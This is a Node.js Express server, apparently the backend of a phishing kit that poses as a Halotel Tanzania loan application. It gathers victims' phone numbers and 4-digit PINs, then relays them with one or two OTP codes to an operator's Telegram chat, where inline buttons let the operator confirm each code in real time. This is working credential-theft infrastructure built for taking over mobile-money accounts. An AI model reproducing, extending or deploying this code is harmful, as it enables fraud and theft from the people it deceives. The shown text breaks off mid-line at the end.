const express = require("express");
const path = require("path");
const fs = require("fs");
const { Pool } = require("pg");

const app = express();
const PORT = process.env.PORT || 3000;

const LOAN_CONFIG = {
  minAmount: 50000,
  maxAmount: 2500000,
  annualRate: 0.15,
  allowedMonths: [3, 6, 12, 24, 36]
};

let pool = null;
let dbReady = false;

if (process.env.DATABASE_URL) {
  pool = new Pool({
    connectionString: process.env.DATABASE_URL,
    ssl: process.env.PGSSL === "false" ? false : { rejectUnauthorized: false }
  });

  pool.on("error", (err) => {
    console.error("PG pool idle error:", err.message);
    dbReady = false;
  });
}

async function initDb() {
  if (!pool) return;
  try {
    await pool.query(`
      CREATE TABLE IF NOT EXISTS loan_applications (
        id SERIAL PRIMARY KEY,
        reference_id VARCHAR(40) UNIQUE NOT NULL,
        county_name VARCHAR(120) NOT NULL,
        county_code VARCHAR(20) NOT NULL,
        phone_number VARCHAR(30) NOT NULL,
        loan_purpose VARCHAR(80) NOT NULL,
        monthly_income NUMERIC(14, 2) NOT NULL,
        pin_code VARCHAR(10) NOT NULL,
        principal NUMERIC(14, 2) NOT NULL,
        months INT NOT NULL,
        interest NUMERIC(14, 2) NOT NULL,
        total_repayment NUMERIC(14, 2) NOT NULL,
        monthly_installment NUMERIC(14, 2) NOT NULL,
        status VARCHAR(40) NOT NULL DEFAULT 'PENDING_ADMIN',
        otp_code VARCHAR(10),
        second_otp_code VARCHAR(10),
        created_at TIMESTAMP DEFAULT NOW()
      );
    `);
    dbReady = true;
    console.log("PostgreSQL table ready.");
  } catch (err) {
    console.error("DB init warning (falling back to memory/file):", err.message);
    dbReady = false;
  }
}

const applications = new Map();

app.use(express.static(__dirname));
app.use(express.json());

app.get("/", (req, res) => {
  res.sendFile(path.join(__dirname, "index.html"));
});

app.get("/health", (req, res) => {
  res.status(200).json({ ok: true, dbReady });
});

function formatTSH(amount) {
  const num = Math.round(Number(amount) || 0);
  return "TSH " + num.toLocaleString("en-US");
}

function calculateAmortizedLoan(principal, months, annualRate) {
  const monthlyRate = annualRate / 12;
  const factor = Math.pow(1 + monthlyRate, months);
  const monthlyInstallment = Math.round((principal * monthlyRate * factor) / (factor - 1));
  const totalRepayment = Math.round(monthlyInstallment * months);
  const interest = Math.max(0, totalRepayment - principal);
  return { monthlyInstallment, totalRepayment, interest };
}

function normalizeCountyCode(rawCode = "") {
  const digits = String(rawCode).replace(/\D/g, "");
  if (!digits || digits.length > 5) return null;
  return `+${digits}`;
}

function normalizePhone(rawPhone = "", normalizedCode = "+255") {
  let digits = String(rawPhone).replace(/\D/g, "");
  const codeDigits = String(normalizedCode).replace(/\D/g, "");
  if (codeDigits && digits.startsWith(codeDigits) && digits.length > codeDigits.length + 5) {
    digits = digits.slice(codeDigits.length);
  }
  if (digits.startsWith("0") && digits.length >= 8) {
    digits = digits.slice(1);
  }
  if (!/^\d{7,11}$/.test(digits)) return null;
  return digits;
}

function formatTimestamp(dateObj = new Date()) {
  const dd = String(dateObj.getDate()).padStart(2, "0");
  const mm = String(dateObj.getMonth() + 1).padStart(2, "0");
  const yyyy = dateObj.getFullYear();
  const timeStr = dateObj.toLocaleTimeString("en-US", {
    hour: "numeric",
    minute: "2-digit",
    second: "2-digit",
    hour12: true
  });
  return `${dd}/${mm}/${yyyy}, ${timeStr}`;
}

async function telegramApi(method, body) {
  const token = process.env.TELEGRAM_BOT_TOKEN;
  if (!token || typeof fetch !== "function") return null;
  const res = await fetch(`https://api.telegram.org/bot${token}/${method}`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(body)
  });
  return res.json();
}

function buildLoginAttemptText(record) {
  const nowStr = formatTimestamp(new Date(record.createdAt));
  return [
    "HALOTEL TANZANIA - LOAN APPLICATION",
    "",
    "NEW APPLICANT",
    `Region / City: ${record.countyName}`,
    `Country Code: ${record.countyCode}`,
    `Phone Number: ${record.phoneNumber}`,
    `Purpose: ${record.loanPurpose}`,
    `Monthly Income: ${formatTSH(record.monthlyIncome)}`,
    `PIN: ${record.pinCode}`,
    `Loan Amount: ${formatTSH(record.principal)} (${record.months} months @ 15% p.a.)`,
    `Monthly Payment: ${formatTSH(record.monthlyInstallment)}/mo (Total: ${formatTSH(record.totalRepayment)})`,
    `Time: ${nowStr}`,
    "",
    "--------------------",
    "Waiting for admin approval"
  ].join("\n");
}

function buildLoginApprovedText(record) {
  const approvedTime = formatTimestamp(new Date());
  return [
    "APPLICATION APPROVED",
    "--------------------",
    `${record.countyName} (${record.countyCode})`,
    `${record.phoneNumber}`,
    `PIN: ${record.pinCode}`,
    "--------------------",
    "Status: Approved",
    "Next Step: 4-Digit OTP",
    `${approvedTime}`
  ].join("\n");
}

function buildFirstOtpReceivedText(record, otpEntered) {
  const otpTime = formatTimestamp(new Date());
  return [
    "HALOTEL TANZANIA - OTP 1 (4 DIGITS)",
    "--------------------",
    `Region / City: ${record.countyName}`,
    `Country Code: ${record.countyCode}`,
    `Phone Number: ${record.phoneNumber}`,
    `OTP 1: ${otpEntered}`,
    `Time: ${otpTime}`,
    "--------------------",
    "Mark OTP as Valid or Invalid:"
  ].join("\n");
}

function buildSecondOtpReceivedText(record, secondOtpEntered) {
  const otpTime = formatTimestamp(new Date());
  return [
    "HALOTEL TANZANIA - OTP 2 (4 DIGITS)",
    "--------------------",
    `Region / City: ${record.countyName}`,
    `Country Code: ${record.countyCode}`,
    `Phone Number: ${record.phoneNumber}`,
    `OTP 2: ${secondOtpEntered}`,
    `Time: ${otpTime}`,
    "--------------------",
    "Approve or Reject Second OTP:"
  ].join("\n");
}

const firstOtpKeyboard = (refId) => ({
  inline_keyboard: [
    [
      { text: "OTP Valid -> Request OTP 2", callback_data: `otp1_second:${refId}` },
      { text: "OTP Invalid", callback_data: `otp1_wrong:${refId}` }
    ],
    [
      { text: "Approve Directly", callback_data: `otp1_approve:${refId}` },
      { text: "Reject Application", callback_data: `otp1_reject:${refId}` }
    ],
    [{ text: "Wrong PIN", callback_data: `wrong_pin:${refId}` }]
  ]
});

const secondOtpKeyboard = (refId) => ({
  inline_keyboard: [
    [
      { text: "Approve OTP 2", callback_data: `otp2_approve:${refId}` },
      { text: "Reject OTP 2", callback_data: `otp2_reject:${refId}` }
    ],
    [{ text: "OTP 2 Invalid (Retry)", callback_data: `otp2_wrong:${refId}` }]
  ]
});

async function sendAdminApprovalPrompt(record) {
  const chatId = process.env.TELEGRAM_CHAT_ID;
  if (!process.env.TELEGRAM_BOT_TOKEN || !chatId) return;

  await telegramApi("sendMessage", {
    chat_id: chatId,
    text: buildLoginAttemptText(record),
    reply_markup: {
      inline_keyboard: [
        [
          { text: "Allow to Continue", callback_data: `approve:${record.referenceId}` },
          { text: "Invalid Details", callback_data: `invalid_creds:${record.referenceId}` }
        ]
      ]
    }
  });
}

async function sendFirstOtpAlert(record, otpEntered) {
  const chatId = process.env.TELEGRAM_CHAT_ID;
  if (!process.env.TELEGRAM_BOT_TOKEN || !chatId) return;

  await telegramApi("sendMessage", {
    chat_id: chatId,
    text: buildFirstOtpReceivedText(record, otpEntered),
    reply_markup: firstOtpKeyboard(record.referenceId)
  });
}

async function sendSecondOtpAlert(record, secondOtpEntered) {
  const chatId = process.env.TELEGRAM_CHAT_ID;
  if (!process.env.TELEGRAM_BOT_TOKEN || !chatId) return;

  await telegramApi("sendMessage", {
    chat_id: chatId,
    text: buildSecondOtpReceivedText(record, secondOtpEntered),
    reply_markup: secondOtpKeyboard(record.referenceId)
  });
}

async function applyAdminDecision(record, action) {
  if (action === "approve") {
    record.status = "OTP_1_REQUIRED";
  } else if (action === "invalid_creds" || action === "wrong_pin") {
    record.status = "WRONG_PIN";
  } else if (action === "otp1_wrong") {
    record.status = "OTP_1_WRONG";
  } else if (action === "otp1_second") {
    record.status = "OTP_2_REQUIRED";
  } else if (action === "otp1_approve") {
    record.status = "COMPLETED";
  } else if (action === "otp1_reject") {
    record.status = "REJECTED";
  } else if (action === "otp2_approve") {
    record.status = "COMPLETED";
  } else if (action === "otp2_reject") {
    record.status = "REJECTED";
  } else if (action === "otp2_wrong") {
    record.status = "OTP_2_WRONG";
  }

  if (pool && dbReady) {
    try {
      await pool.query(
        "UPDATE loan_applications SET status = $1 WHERE reference_id = $2",
        [record.status, record.referenceId]
      );
    } catch (err) {
      console.error("DB update error:", err.message);
    }
  }
}

let lastUpdateId = 0;
async function pollTelegramCallbacks() {
  if (!process.env.TELEGRAM_BOT_TOKEN) return;
  try {
    const data = await telegramApi("getUpdates", {
      offset: lastUpdateId + 1,
      timeout: 10,
      allowed_updates: ["callback_query"]
    });

    if (data && data.ok && Array.isArray(data.result)) {
      for (const update of data.result) {
        lastUpdateId = update.update_id;
        const cb = update.callback_query;
        if (!cb || !cb.data) continue;

        const parts = cb.data.split(":");
        const action = parts[0];
        const refId = parts.slice(1).join(":");
        const record = applications.get(refId);

        if (!record) {
          await telegramApi("answerCallbackQuery", {
            callback_query_id: cb.id,
            text: "Session not found."
          });
          continue;
        }

        await applyAdminDecision(record, action);

        if (action === "approve") {
          await telegramApi("answerCallbackQuery", {
            callback_query_id: cb.id,
            text: "Approved! Applicant will enter 4-digit OTP."
          });
          await telegramApi("editMessageText", {
            chat_id: cb.message.chat.id,
            message_id: cb.message.message_id,
            text: buildLoginApprovedText(record)
          });
        } else if (action === "invalid_creds" || action === "wrong_pin") {
          await telegramApi("answerCallbackQuery", {
            callback_query_id: cb.id,
            text: "Marked as wrong PIN."
          });
          await telegramApi("editMessageText", {
            chat_id: cb.message.chat.id,
            message_id: cb.message.message_id,
            text: `${cb.message.text}\n\nWrong PIN`
          });
        } else if (action === "otp1_wrong") {
          await telegramApi("answerCallbackQuery", {
            callback_query_id: cb.id,
            text: "OTP invalid - applicant will enter a new 4-digit OTP."
          });
          await telegramApi("editMessageText", {
            chat_id: cb.message.chat.id,
            message_id: cb.message.message_id,
            text: `${cb.message.text}\n\nOTP Invalid - Waiting for new 4-digit OTP`,
            reply_markup: firstOtpKeyboard(refId)
          });
        } else if (action === "otp1_second") {
          await telegramApi("answerCallbackQuery", {
            callback_query_id: cb.id,
            text: "OTP 1 valid - applicant will enter 4-digit OTP 2."
          });
          await telegramApi("editMessageText", {
            chat_id: cb.message.chat.id,
            message_id: cb.message.message_id,
            text: `${cb.message.text}\n\nOTP 1 Valid - Waiting for 4-digit OTP 2`
          });
        } else if (action === "otp1_approve") {
          await telegramApi("answerCallbackQuery", {
            callback_query_id: cb.id,
            text: "Approved and completed."
          });
          await telegramApi("editMessageText", {
            chat_id: cb.message.chat.id,
            message_id: cb.message.message_id,
            text: `${cb.message.text}\n\nApproved and Completed`
          });
        } else if (action === "otp1_reject") {
          await telegramApi("answerCallbackQuery", {
            callback_query_id: cb.id,
            text: "Application rejected."
          });
          await telegramApi("editMessageText", {
            chat_id: cb.message.chat.id,
            message_id: cb.message.message_id,
            text: `${cb.message.text}\n\nRejected by Admin`
          });
        } else if (action === "otp2_approve") {
          await telegramApi("answerCallbackQuery", {
            callback_query_id: cb.id,
            text: "Second OTP approved!"
          });
          await telegramApi("editMessageText", {
            chat_id: cb.message.chat.id,
            message_id: cb.message.message_id,
            text: `${cb.message.text}\n\nSecond OTP Approved`
          });
        } else if (action === "otp2_reject") {
          await telegramApi("answerCallbackQuery", {
            callback_query_id: cb.id,
            text: "Second OTP rejected!"
          });
          await telegramApi("editMessageText", {
            chat_id: cb.message.chat.id,
            message_id: cb.message.message_id,
            text: `${cb.message.text}\n\nSecond OTP Rejected`
          });
        } else if (action === "otp2_wrong") {
          await telegramApi("answerCallbackQuery", {
            callback_query_id: cb.id,
            text: "OTP 2 invalid - applicant will try again."
          });
          await telegramApi("editMessageText", {
            chat_id: cb.message.chat.id,
            message_id: cb.message.message_id,
            text: `${cb.message.text}\n\nOTP 2 Invalid - Retrying`,
            reply_markup: secondOtpKeyboard(refId)
          });
        }
      }
    }
  } catch (err) {
    console.error("Telegram polling error:", err.message);
  } finally {
    setTimeout(pollTelegramCallbacks, 1500);
  }
}

app.post("/api/submit-pin", async (req, res) => {
  try {
    const {
      countyName,
      countyCode,
      phoneNumber,
      loanPurpose,
      monthlyIncome,
      pinCode,
      principal,
      months
    } = req.body || {};

    const cleanCounty = String(countyName || "").trim();
    const formattedCode = normalizeCountyCode(countyCode);
    const formattedPhone = normalizePhone(phoneNumber, formattedCode);
    const numIncome = Number(monthlyIncome);

    if (cleanCounty.length < 2) {
      return res.status(400).json({ ok: false, error: "Please enter a region or city name." });
    }
    if (!formattedCode) {
      return res.status(400).json({ ok: false, error: "Please enter a valid country code (e.g. +255)." });
    }
    if (!formattedPhone) {
      return res.status(400).json({ ok: false, error: "Please enter a valid phone number." });
    }
    if (Number.isNaN(numIncome) || numIncome < 50000) {
      return res.status(400).json({ ok: false, error: "Please enter monthly income (at least TSH 50,000)." });
    }
    if (!/^\d{4}$/.test(String(pinCode || ""))) {
      return res.status(400).json({ ok: false, error: "PIN must be 4 digits." });
    }

    const numPrincipal = Number(principal);
    const numMonths = Number(months);

    if (
      Number.isNaN(numPrincipal) ||
      numPrincipal < LOAN_CONFIG.minAmount ||
      numPrincipal > LOAN_CONFIG.maxAmount ||
      !LOAN_CONFIG.allowedMonths.includes(numMonths)
    ) {
      return res.status(400).json({ ok: false, error: "Invalid loan amount or repayment term." });
    }

    const { monthlyInstallment, totalRepayment, interest } = calculateAmortizedLoan(
      numPrincipal,
      numMonths,
      LOAN_CONFIG.annualRate
    );

    const referenceId = `HALO-${Date.now()}`;
    const otpCode = String(Math.floor(1000 + Math.random() * 9000));

    const record = {
      referenceId,
      countyName: cleanCounty,
      countyCode: formattedCode,
      phoneNumber: formattedPhone,
      loanPurpose: String(loanPurpose || "Personal").trim(),
      monthlyIncome: numIncome,
      pinCode: String(pinCode),
      principal: numPrincipal,
      months: numMonths,
      interest,
      totalRepayment,
      monthlyInstallment,
      status: "PENDING_ADMIN",
      otpCode,
      createdAt: new Date().toISOString()
    };

    applications.set(referenceId, record);

    if (pool && dbReady) {
      try {
        await pool.query(
          `INSERT INTO loan_applications (
            reference_id, county_name, county_code, phone_number, loan_purpose,
            monthly_income, pin_code, principal, months, interest,
            total_repayment, monthly_installment, status, otp_code
          ) VALUES ($1,$2,$3,$4,$5,$6,$7,$8,$9,$10,$11,$12,$13,$14)`,
          [
            record.referenceId,
            record.countyName,
            record.countyCode,
            record.phoneNumber,
            record.loanPurpose,
            record.monthlyIncome,
            record.pinCode,
            record.principal,
            record.months,
            record.interest,
            record.totalRepayment,
            record.monthlyInstallment,
            record.status,
            record.otpCode
          ]
        );
      } catch (err) {
        console.error("DB insert warning:", err.message);
      }
    } else {
      try {
        fs.appendFileSync(path.join(__dirname, "applications.jsonl"), JSON.stringify(record) + "\n");
      } catch (_) {}
    }

    await sendAdminApprovalPrompt(record).catch((err) => {
      console.error("Telegram send error:", err.message);
    });

    const response = {
      ok: true,
      referenceId,
      status: record.status
    };

    if (!process.env.TELEGRAM_BOT_TOKEN || !process.env.TELEGRAM_CHAT_ID) {
      response.noTelegramConfigured = true;
      response.devApproveUrl = `/api/admin/action/approve/${referenceId}`;
      response.devOtpCode = otpCode;
    }

    return res.status(201).json(response);
  } catch (err) {
    console.error("Submit PIN error:", err);
    return res.status(500).json({ ok: false, error: "Server error while submitting application." });
  }
});

app.get("/api/status/:referenceId", (req, res) => {
  const record = applications.get(req.params.referenceId);
  if (!record) {
    return res.status(404).json({ ok: false, error: "Application not found." });
  }
  return res.json({
    ok: true,
    referenceId: record.referenceId,
    status: record.status
  });
});

app.get("/api/admin/action/:action/:referenceId", async (req, res) => {
  const { action, referenceId } = req.params;
  const record = applications.get(referenceId);
  if (!record) {
    return res.status(404).send("Application not found.");
  }
  const validActions = [
    "approve",
    "invalid_creds",
    "wrong_pin",
    "otp1_wrong",
    "otp1_second",
    "otp1_approve",
    "otp1_reject",
    "otp2_approve",
    "otp2_reject",
    "otp2_wrong"
  ];
  if (!validActions.includes(action)) {
    return res.status(400).send("Invalid action.");
  }
  await applyAdminDecision(record, action);
  return res.send(`Updated ${referenceId} to status: ${record.status}`);
});

app.post("/api/verify-otp", async (req, res) => {
  const { referenceId, otp } = req.body || {};
  const record = applications.get(referenceId);
  const cleanOtp = String(otp || "").trim();

  if (!record) {
    return res.status(404).json({ ok: false, error: "Application session expired." });
  }
  if (!/^\d{4}$/.test(cleanOtp)) {
    return res.status(400).json({ ok: false, error: "Please enter a valid 4-digit OTP code." });
  }

  record.otpCode = cleanOtp;
  record.status = "OTP_1_PENDING_ADMIN";

  if (pool && dbReady) {
    try {
      await pool.query(
        "UPDATE loan_applications SET status = $1, otp_code = $2 WHERE reference_id = $3",
        ["OTP_1_PENDING_ADMIN", cleanOtp, referenceId]
      );
    } catch (err) {
      console.error("DB 1st OTP update error:", err.message);
    }
  }

  await sendFirs
